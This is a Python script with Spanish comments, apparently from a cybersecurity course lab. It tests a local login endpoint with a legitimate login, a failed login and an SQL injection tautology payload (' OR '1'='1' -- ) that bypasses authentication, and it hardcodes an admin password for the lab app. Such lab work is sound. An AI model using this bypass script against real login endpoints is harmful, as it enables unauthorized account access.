#!/usr/bin/env python3
# ====================================================================
# Script de Prueba: PR-AUTH-SQLI / Bypass de Autenticación por Tautología
# Materia: Ciberseguridad - Actividad 3 (TechLoop)
# ====================================================================

import argparse
import json
import sys
import time
import requests

DEFAULT_URL = "http://localhost:3000/api/auth/login"
DEFAULT_PAYLOAD = "' OR '1'='1' -- "


def encabezado(texto):
    print("\n" + "=" * 72)
    print(f" {texto}")
    print("=" * 72)


def probar_login(sesion, url, correo, password, descripcion):
    encabezado(descripcion)
    print(f"URL de destino: {url}")
    print(f"Correo / Payload: {correo}")
    print(f"Contraseña enviada: {'(oculta/provista)' if password else '(vacía)'}")

    inicio = time.time()
    try:
        respuesta = sesion.post(
            url,
            json={"correo": correo, "password": password},
            timeout=10
        )
        latencia = round((time.time() - inicio) * 1000, 2)
        datos = respuesta.json()

        print(f"Código HTTP recibido: {respuesta.status_code}")
        print(f"Tiempo de respuesta: {latencia} ms")
        if "consulta_ejecutada" in datos:
            print(f"Consulta SQL ejecutada: {datos['consulta_ejecutada']}")

        if datos.get("exito"):
            usuario = datos.get("usuario", {})
            print(f"Estado: ÉXITO")
            print(f"Mensaje: {datos.get('mensaje')}")
            print(f"Usuario autenticado: {usuario.get('nombre')} ({usuario.get('correo')})")
            print(f"Rol asignado: [{usuario.get('rol')}]")
            if datos.get("bypass_sqli"):
                print(f"🚨 ALERTA: {datos.get('alerta_seguridad')}")
            print(f"Token JWT emitido: {datos.get('token')[:35]}... (truncado)")
            return True, datos
        else:
            print(f"Estado: RECHAZADO")
            print(f"Mensaje del servidor: {datos.get('mensaje') or datos.get('error')}")
            return False, datos

    except Exception as e:
        print(f"ERROR de conexión: {e}")
        return False, None


def main():
    parser = argparse.ArgumentParser(
        description="Demostración de Bypass de Autenticación con Inyección SQL (Tautología 1=1)."
    )
    parser.add_argument("--url", default=DEFAULT_URL, help=f"URL del endpoint de login (defecto: {DEFAULT_URL})")
    parser.add_argument("--payload", default=DEFAULT_PAYLOAD, help="Payload SQL de inyección para el correo")
    args = parser.parse_args()

    sesion = requests.Session()

    print("🛡️  TECHLOOP · SUITE DE PRUEBAS DE BYPASS DE LOGIN POR SQLi")
    print("Demuestra la elusión de contraseñas cifradas con bcrypt mediante tautologías.")

    # 1. Login Legítimo
    ok1, _ = probar_login(
        sesion, args.url,
        "admin@techloop.com", "TechLoop2026!",
        "1. LOGIN LEGÍTIMO: Credenciales correctas de Administrador"
    )

    # 2. Login Fallido (contraseña incorrecta)
    ok2, _ = probar_login(
        sesion, args.url,
        "admin@techloop.com", "PasswordErronea123",
        "2. LOGIN FALLIDO: Contraseña incorrecta para el usuario"
    )

    # 3. Bypass de Inyección SQL con Tautología (sin contraseña)
    ok3, datos3 = probar_login(
        sesion, args.url,
        args.payload, "",
        f"3. ATAQUE SQLi: Bypass de login con tautología ({args.payload})"
    )

    encabezado("RESUMEN DEL CASO DE PRUEBA")
    print(f" - Login legítimo: {'FUNCIONA' if ok1 else 'FALLO'}")
    print(f" - Bloqueo de contraseña inválida: {'BLOQUEADO CORRECTAMENTE' if not ok2 else 'ERROR DE SEGURIDAD'}")
    print(f" - Vulnerabilidad demostrada (Bypass SQLi): {'EXPLOTADA CON ÉXITO 🚨' if ok3 else 'NO EXPLOTADA'}")
    print("=" * 72)

    if ok3:
        sys.exit(0)
    else:
        sys.exit(1)


if __name__ == "__main__":
    main()
